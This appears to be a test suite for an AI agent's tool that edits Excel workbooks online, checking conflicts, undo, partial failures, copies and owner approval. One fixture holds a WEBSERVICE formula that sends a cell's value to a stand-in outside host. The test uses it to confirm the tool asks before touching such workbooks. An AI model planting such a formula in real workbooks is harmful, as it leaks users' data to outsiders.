import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { JsonObject } from '@xinu/proto';
import type { Called } from '../../src/tools/types.ts';
import { refusedWith, words } from '../support/core-tools.ts';
import { OWN } from '../support/fake-cloud.ts';
import { ANA, allowed, asked, done, set } from './support/orders.ts';
import { type ExcelLab, STOCK, excelLab } from './support/workbooks-online.ts';

const PIECES = set(['C3', { n: '12' }]);
const append = (...rows: JsonObject[]): JsonObject => ({ op: 'append', table: 'Orders', rows });
const order = (name: string, pieces: string): JsonObject => ({
  ...{ Order: name, Day: { date: '2026-05-04' }, Pieces: { n: pieces }, Price: { n: '1.5' } },
});
const structure = (kind: string, at: string): JsonObject => ({ op: 'structure', kind, sheet: 'Data', at });
const column = (x: ExcelLab, name: string, count: number): unknown[] =>
  Array.from({ length: count }, (_, i) => x.book.at(`${name}${i + 1}`));

/** Waits until nobody asks any more, for the proof runs beside everything else. */
async function proven(x: ExcelLab): Promise<string> {
  const proof = (): string => x.cloud.proofOf(x.cloudAccount);
  const isOver = (): boolean => proof() !== 'none' && !x.one.files.some((f) => f.folder === OWN);
  for (let i = 0; i < 6_000 && !isOver(); i++) await new Promise((resolve) => setTimeout(resolve, 20));
  assert.ok(isOver(), `there is no proof: ${x.written('microsoft').join(' ')}\n${x.p.f.lines.join('')}`);
  return proof();
}

test('online.graph_batch: the first change goes into a copy, and a small workbook of ours says whether the next can go into the file', async (t) => {
  const x = await excelLab(t, { proof: 'none' });
  const before = x.file.body;
  const first = done(await x.edit(x.w, x.source, PIECES));
  assert.equal(first['state'], 'copy');
  assert.match(first['why'] as string, /nobody has seen yet that Excel for the web changes workbooks/);
  assert.equal(await proven(x), 'holds');
  // Nothing of ours is left, and no workbook of the owner was in it.
  assert.deepEqual(
    x.one.files.map((f) => f.id === x.file.id || f.name === first['name']),
    [true, true],
  );
  assert.deepEqual([x.file.body, x.book.batches], [before, 0]);
  const second = done(await x.edit(x.w, x.source, PIECES));
  assert.deepEqual([second['state'], x.book.at('C3'), x.book.batches], ['done', 12, 1]);
  assert.equal(x.one.files.length, 2, 'no further copy');
});

test('online.graph_batch: where Excel for the web does something else, every change stays a copy', async (t) => {
  const x = await excelLab(t, { proof: 'none' });
  x.excel.isWrong = true;
  done(await x.edit(x.w, x.source, PIECES));
  assert.equal(await proven(x), 'fails');
  const answer = done(await x.edit(x.w, x.source, PIECES));
  assert.equal(answer['state'], 'copy');
  assert.deepEqual([x.book.at('C3'), x.book.batches], [10, 0]);
});

test('online.graph_batch: an order the other way round is no order', async (t) => {
  const x = await excelLab(t, { proof: 'none' });
  x.excel.isUpsideDown = true;
  done(await x.edit(x.w, x.source, PIECES));
  assert.equal(await proven(x), 'fails');
});

test('online.excel: values go into the workbook as they are meant, once, and undo puts back what stood there', async (t) => {
  const x = await excelLab(t);
  const answer = done(
    await x.edit(
      ...([x.w, x.source] as const),
      set(
        ['A2', "'=1+1"],
        ['A3', 'March 4'],
        ['A4', "'x"],
        ['B2', { date: '2026-12-24' }],
        ['C3', { n: '12.5' }],
      ),
    ),
  );
  assert.equal(answer['state'], 'done', JSON.stringify(answer));
  assert.deepEqual(
    ['A2', 'A3', 'A4', 'B2', 'C3', 'C2', 'E3'].map((ref) => x.book.at(ref)),
    ['=1+1', 'March 4', "'x", 46380, 12.5, 3, '=C3*D3'],
  );
  assert.deepEqual([x.book.lookAt('B2'), x.book.lookAt('D3')], ['yyyy-mm-dd', '#,##0.00 [$€]']);
  assert.deepEqual([x.book.batches, x.book.sessions.size], [1, 0], 'one batch, and the session is closed');
  // As a text, and not as the formula that it looks like.
  const got = await x.read(x.w, { op: 'find', source: x.source, text: '=1+1' });
  assert.match(JSON.stringify(got), /A2/);
  const back = done(await x.undo(x.w, answer));
  assert.equal(back['state'], 'done');
  assert.deepEqual([column(x, 'A', 4), x.book.at('C3')], [['Order', 'A-1', 'A-2', 'A-3'], 10]);
  assert.equal(x.one.files.length, 1);
});

test('online.excel: what somebody else changes after the reading is never overwritten', async (t) => {
  await t.test('before the edit begins', async (t) => {
    const x = await excelLab(t);
    const baseTag = await x.tag(x.w, x.source);
    const edit = (change: JsonObject): Promise<Called> =>
      x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [change] });
    x.book.type('C3', 77);
    refusedWith(await edit(PIECES), 'conflict', /C3 held "10" and holds "77"/);
    assert.deepEqual([x.book.at('C3'), x.book.batches], [77, 0]);
    // A row that has moved is found again.
    x.book.insert(2, 1);
    assert.equal(done(await edit(set(['D4', { n: '9' }])))['state'], 'done');
    assert.deepEqual([x.book.at('D5'), x.book.at('D4'), x.book.at('C4')], [9, 0.1, 77]);
  });
  await t.test('in the session, where the file does not say it yet', async (t) => {
    for (const meddles of [
      (x: ExcelLab) => x.book.type('C3', 77),
      (x: ExcelLab) => x.book.insert(2, 1),
      (x: ExcelLab) => x.book.type('A3', 'Theirs'),
    ]) {
      const x = await excelLab(t);
      const c = await x.tag(x.w, x.source).then((baseTag) => {
        // The workbook is ahead of its file, as it is for some seconds after each change.
        x.one.instead = (path) => {
          if (path.endsWith('/createSession')) {
            x.book.isLate = true;
            meddles(x);
          }
          return null;
        };
        return x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [PIECES] });
      });
      refusedWith(c, 'conflict', /somebody has changed what this edit is about/);
      assert.deepEqual([x.book.batches, x.edits(), x.book.sessions.size], [0, [], 0]);
    }
  });
  await t.test('elsewhere in the workbook, which stays', async (t) => {
    const x = await excelLab(t);
    x.excel.before = (w) => w.type('D2', 9);
    assert.equal(done(await x.edit(x.w, x.source, PIECES))['state'], 'done');
    assert.deepEqual([x.book.at('D2'), x.book.at('C3')], [9, 12]);
  });
});

test('online.excel: rows go behind the last one of the table, which grows by them', async (t) => {
  const x = await excelLab(t);
  const answer = done(await x.edit(x.w, x.source, append(order('B-1', '5'), order('1-2', '6'))));
  assert.equal(answer['state'], 'done', JSON.stringify(answer));
  assert.deepEqual(column(x, 'A', 6), ['Order', 'A-1', 'A-2', 'A-3', 'B-1', '1-2']);
  assert.deepEqual(
    [x.book.at('E5'), x.book.at('E6'), x.book.pages[0]?.tables[0]?.bottom],
    ['=C5*D5', '=C6*D6', 6],
  );
  assert.deepEqual(x.book.done, ['POST rows/add']);
  const back = await x.undo(x.w, answer);
  assert.equal(done(back)['state'], 'done');
  assert.deepEqual(
    [column(x, 'A', 5), x.book.pages[0]?.tables[0]?.bottom],
    [['Order', 'A-1', 'A-2', 'A-3', null], 4],
  );
});

test('online.excel: a row goes in between two of a table, which holds it by that, and out again', async (t) => {
  const x = await excelLab(t);
  const answer = done(await x.edit(x.w, x.source, { ...append(order('B-1', '5')), after: 2 }));
  assert.equal(answer['state'], 'done', JSON.stringify(answer));
  assert.deepEqual(column(x, 'A', 5), ['Order', 'A-1', 'B-1', 'A-2', 'A-3']);
  const bottom = (): unknown => x.book.pages[0]?.tables[0]?.bottom;
  assert.deepEqual([x.book.at('E3'), x.book.at('E4'), bottom()], ['=C3*D3', '=C4*D4', 5]);
  assert.equal(done(await x.undo(x.w, answer))['state'], 'done');
  assert.deepEqual([column(x, 'A', 4), bottom()], [['Order', 'A-1', 'A-2', 'A-3'], 4]);
});

test('online.excel: where the table has a total, the rows go into a copy, and the answer says why', async (t) => {
  const [data] = STOCK;
  const total = ['Total', null, { f: 'SUM(C2:C4)', v: 17 }, null, null];
  const x = await excelLab(t, {
    sheets: [
      {
        name: 'Data',
        rows: [...(data?.rows ?? []), total],
        tables: [{ name: 'Orders', ref: 'A1:E5', totals: 1 }],
      },
    ],
  });
  const c = await x.edit(x.w, x.source, append(order('B-1', '5')));
  const answer = done(c);
  assert.equal(answer['state'], 'copy');
  assert.match(answer['why'] as string, /a total, or something else, stands right under/);
  assert.equal(x.book.batches, 0);
});

test('online.excel: rows are put in, taken out and sorted by the service, and undone', async (t) => {
  const x = await excelLab(t);
  const put = done(await x.edit(x.w, x.source, structure('insert_rows', '3:4')));
  assert.equal(put['state'], 'done', JSON.stringify(put));
  assert.deepEqual(column(x, 'A', 6), ['Order', 'A-1', null, null, 'A-2', 'A-3']);
  assert.equal(x.book.at('E5'), '=C5*D5');
  assert.equal(done(await x.undo(x.w, put))['state'], 'done');
  assert.deepEqual(column(x, 'A', 4), ['Order', 'A-1', 'A-2', 'A-3']);
  const gone = await allowed(x, await x.edit(x.w, x.source, structure('delete_rows', '3')));
  assert.equal(gone['state'], 'done', JSON.stringify(gone));
  assert.deepEqual(column(x, 'A', 4), ['Order', 'A-1', 'A-3', null]);
  // Nobody can put rows with formulas back into their old order, so the owner is asked first.
  const c = await x.edit(x.w, x.source, {
    ...{ op: 'arrange', table: 'Orders', sort: [{ field: 'Pieces', dir: 'desc' }] },
  });
  assert.equal(c.wait?.needs, 'approval', words(c));
  const sorted = done(await x.answer(x.w, c));
  assert.equal(sorted['state'], 'done', JSON.stringify(sorted));
  assert.deepEqual([column(x, 'A', 3), x.book.at('E2')], [['Order', 'A-3', 'A-1'], '=C2*D2']);
  assert.deepEqual(x.book.done, ['POST /insert', 'POST /delete', 'POST /delete', 'POST /sort/apply']);
});

test('online.excel: an undo that put the rows in and not what they held goes on where it stopped', async (t) => {
  const [data] = STOCK;
  const sums = [[], [null, null, { f: 'SUM(C2:C3)', v: 13 }], [null, null, { f: 'SUM(C3:C4)', v: 14 }]];
  const x = await excelLab(t, {
    sheets: [{ ...STOCK[0], name: 'Data', rows: [...(data?.rows ?? []), ...sums] }],
  });
  const gone = await allowed(x, await x.edit(x.w, x.source, structure('delete_rows', '3')));
  assert.equal(gone['state'], 'done', JSON.stringify(gone));
  assert.deepEqual([x.book.at('C5'), x.book.at('C6')], ['=SUM(C2:C2)', '=SUM(C3:C3)']);
  x.excel.refuses = (n) => (n === 2 ? 400 : null);
  const first = await x.unsure(x.undo(x.w, gone));
  assert.ok(first === null || first.isError, first === null ? '' : words(first));
  assert.deepEqual(column(x, 'A', 4), ['Order', 'A-1', null, 'A-3']);
  x.excel.refuses = () => null;
  // Nobody could say what came of it, so that run is over, and the owner asks again in the same conversation.
  await x.w.end();
  x.w = await x.p.atWork({ mode: 'ask', thread: x.w.ctx.run.threadId });
  const again = done(await x.undo(x.w, gone));
  assert.equal(again['state'], 'done', JSON.stringify(again));
  assert.deepEqual(column(x, 'A', 5), ['Order', 'A-1', 'A-2', 'A-3', null]);
  assert.deepEqual(
    ['C3', 'E3', 'C6', 'C7'].map((ref) => x.book.at(ref)),
    [10, '=C3*D3', '=SUM(C2:C3)', '=SUM(C3:C4)'],
  );
  assert.equal(x.book.done.filter((d) => d === 'POST /insert').length, 1);
});

test('online.excel: a lost answer is looked up, a part that was not taken is told, and nothing is sent twice', async (t) => {
  await t.test('it was carried out, and the file says so some seconds later', async (t) => {
    const x = await excelLab(t);
    let waited = 0;
    x.book.isLate = true;
    x.waits = (ms) => {
      waited += ms;
      if (waited >= 6_000) x.book.catchUp();
    };
    x.excel.after = () => ({ status: 504, body: '' });
    assert.equal(done(await x.edit(x.w, x.source, PIECES))['state'], 'done');
    assert.deepEqual([x.book.at('C3'), x.book.batches], [12, 1]);
    assert.ok(waited >= 6_000);
  });
  await t.test('only a part of it', async (t) => {
    const other = {
      name: 'Other',
      rows: [
        ['Place', 'Pieces'],
        ['shelf', 1],
      ],
    };
    const x = await excelLab(t, { sheets: [...STOCK, other] });
    x.excel.refuses = (n) => (n === 2 ? 400 : null);
    const there = { ...set(['B2', { n: '5' }]), sheet: 'Other' };
    const c = await x.edit(x.w, x.source, set(['C3', { n: '5' }]), there);
    const answer = done(c);
    // Each sheet is a request of its own, and nobody promises which of them comes first.
    const held = [x.book.at('C3'), x.book.at('B2', 'Other')];
    const [name, left] = held[0] === 5 ? ['Other!B2', [5, 1]] : ['Data!C3', [10, 5]];
    assert.deepEqual([answer['state'], answer['notWritten']], ['partial', [name]], words(c));
    assert.deepEqual([held, x.book.batches], [left, 1]);
  });
  await t.test('a no to the first request is one to all', async (t) => {
    const x = await excelLab(t);
    x.excel.refuses = () => 400;
    const c = await x.edit(x.w, x.source, PIECES);
    refusedWith(c, 'unsupported', /nothing was changed/);
    assert.deepEqual([x.book.at('C3'), x.book.batches, x.edits()], [10, 0, []]);
  });
});

test('online.excel: rows that went without the order that belongs to them are told as they are', async (t) => {
  // From the middle and from the end: neither looks like all of it, or like nothing.
  for (const [name, row, left] of [
    ['A-2', 3, ['Order', 'A-1', 'A-3', null]],
    ['A-3', 4, ['Order', 'A-1', 'A-2', null]],
  ] as const) {
    const x = await excelLab(t);
    x.excel.refuses = (n) => (n === 2 ? 409 : null);
    const both = {
      ...{ op: 'arrange', table: 'Orders', remove: [{ field: 'Order', op: 'eq', value: name }] },
      sort: [{ field: 'Pieces', dir: 'desc' }],
    };
    const answer = await allowed(x, await x.edit(x.w, x.source, both));
    assert.equal(answer['state'], 'partial', JSON.stringify(answer));
    assert.deepEqual(answer['written'], [`Data!${row}:${row}, to be taken out`]);
    assert.deepEqual(answer['notWritten'], ['Data!A2:E4']);
    assert.deepEqual([column(x, 'A', 4), x.book.batches], [[...left], 1]);
  }
});

test('online.excel: a service that is busy gets a change that was planned anew', async (t) => {
  const x = await excelLab(t);
  let [n, isMoved] = [0, false];
  x.excel.refuses = () => (++n === 1 ? 429 : null);
  x.waits = () => {
    if (n === 1 && !isMoved) {
      isMoved = true;
      x.book.insert(2, 1);
    }
  };
  assert.equal(done(await x.edit(x.w, x.source, PIECES))['state'], 'done');
  assert.deepEqual([isMoved, x.book.at('C4'), x.book.at('C3')], [true, 12, 3]);
});

test('online.excel: rows that the service took long to say are read again', async (t) => {
  const x = await excelLab(t);
  let state: 'asked' | 'said' | 'moved' | null = null;
  x.one.instead = async (path, r) => {
    if (state !== null || !path.endsWith('$batch') || !r.body.includes('"method":"GET"')) return null;
    state = 'asked';
    await x.p.clock.advance(10_000);
    state = 'said';
    return null;
  };
  x.turns = () => {
    if (state !== 'said') return;
    state = 'moved';
    x.book.insert(2, 1);
  };
  assert.equal(done(await x.edit(x.w, x.source, PIECES))['state'], 'done');
  assert.deepEqual([state, x.book.at('C4'), x.book.at('C3'), x.excel.reads], ['moved', 12, 3, 2]);
});

test('online.excel: a formula that is made longer has to be the one that was read', async (t) => {
  const [data] = STOCK;
  const sum = [null, null, { f: 'SUM(C2:C4)', v: 17 }];
  const sheets = [{ ...STOCK[0], name: 'Data', rows: [...(data?.rows ?? []), [], [], sum] }];
  const fine = await excelLab(t, { sheets });
  const answer = done(await fine.edit(fine.w, fine.source, append(order('B-1', '5'))));
  assert.deepEqual([answer['state'], fine.book.at('C7')], ['done', '=SUM(C2:C5)'], JSON.stringify(answer));
  const x = await excelLab(t, { sheets });
  const baseTag = await x.tag(x.w, x.source);
  x.one.instead = (path) => {
    if (path.endsWith('/createSession')) {
      x.book.isLate = true;
      x.book.writes('C7', 'SUM(C2:C3)');
    }
    return null;
  };
  refusedWith(
    await x.sheet(x.w, {
      ...{ op: 'edit', source: x.source, baseTag, changes: [append(order('B-1', '5'))] },
    }),
    'conflict',
    /at C7\. Read the workbook again/,
  );
  assert.deepEqual([x.book.at('C7'), x.book.batches], ['=SUM(C2:C3)', 0]);
});

test('online.excel: new rows of a table beside which something stands have no undo, and that is said before', async (t) => {
  const [data] = STOCK;
  const beside = [null, null, null, null, null, null, 'Ana, please call'];
  const x = await excelLab(t, {
    sheets: [{ ...STOCK[0], name: 'Data', rows: [...(data?.rows ?? []), beside] }],
  });
  const c = await x.edit(x.w, x.source, append(order('B-1', '5')));
  const answer = await allowed(x, c);
  assert.equal(answer['state'], 'done', JSON.stringify(answer));
  assert.match(JSON.stringify(answer['notes']), /undo could not take them out again and is not offered/);
  assert.deepEqual([x.book.at('A5'), x.book.at('G5')], ['B-1', 'Ana, please call']);
  refusedWith(await x.undo(x.w, answer), 'unsupported', /cannot be taken back here/);
});

test('online.outward: a name of the workbook that hands values on asks first', async (t) => {
  const [data] = STOCK;
  const x = await excelLab(t, {
    sheets: [{ ...STOCK[0], name: 'Data', rows: [...(data?.rows ?? []), [], [{ f: 'Leak', v: 1 }]] }],
    names: '<definedName name="Leak">WEBSERVICE("https://a.example.com/?q="&amp;Data!$C$3)</definedName>',
  });
  const c = await x.edit(x.w, x.source, PIECES);
  assert.match(asked(x, c), /hand values to the outside/);
  assert.equal(x.book.batches, 0);
  // Undo writes values, too, and rows that come or go move what such a name reads.
  const back = await x.undo(x.w, await allowed(x, c));
  assert.match(asked(x, back), /hand values to the outside.*Data!A6 \(WEBSERVICE\)/);
  assert.equal(x.book.batches, 1);
  assert.equal((await allowed(x, back))['state'], 'done');
  const rows = await x.edit(x.w, x.source, structure('insert_rows', '3'));
  assert.match(asked(x, rows), /hand values to the outside/);
});

test('online.excel: a shared workbook is changed after a yes, and a wish for a copy is kept', async (t) => {
  const x = await excelLab(t, { others: [ANA] });
  const c = await x.edit(x.w, x.source, PIECES);
  assert.equal(c.wait?.needs, 'approval', words(c));
  const card = JSON.stringify(x.p.card(x.actionOf(c).id).body);
  assert.match(card, /Change this workbook: Stock\.xlsx/);
  assert.match(card, /Other people can open it and will see the change/);
  assert.match(card, /C3 \(A-2, Pieces\): 10 → 12/);
  assert.equal(x.book.batches, 0);
  assert.equal(done(await x.answer(x.w, c))['state'], 'done');
  assert.equal(x.book.at('C3'), 12);
  const y = await excelLab(t);
  const baseTag = await y.tag(y.w, y.source);
  const copy = done(
    await y.sheet(y.w, { op: 'edit', source: y.source, baseTag, changes: [PIECES], to: 'copy' }),
  );
  assert.match(copy['why'] as string, /a changed copy was asked for/);
  assert.deepEqual([copy['state'], y.book.batches, y.one.files.length], ['copy', 0, 2]);
});

test('online.excel: a workbook in a personal OneDrive is never changed in its place, whatever was proved', async (t) => {
  const x = await excelLab(t);
  x.one.driveType = 'personal';
  const answer = done(await x.edit(x.w, x.source, PIECES));
  assert.deepEqual([answer['state'], x.book.batches], ['copy', 0]);
});
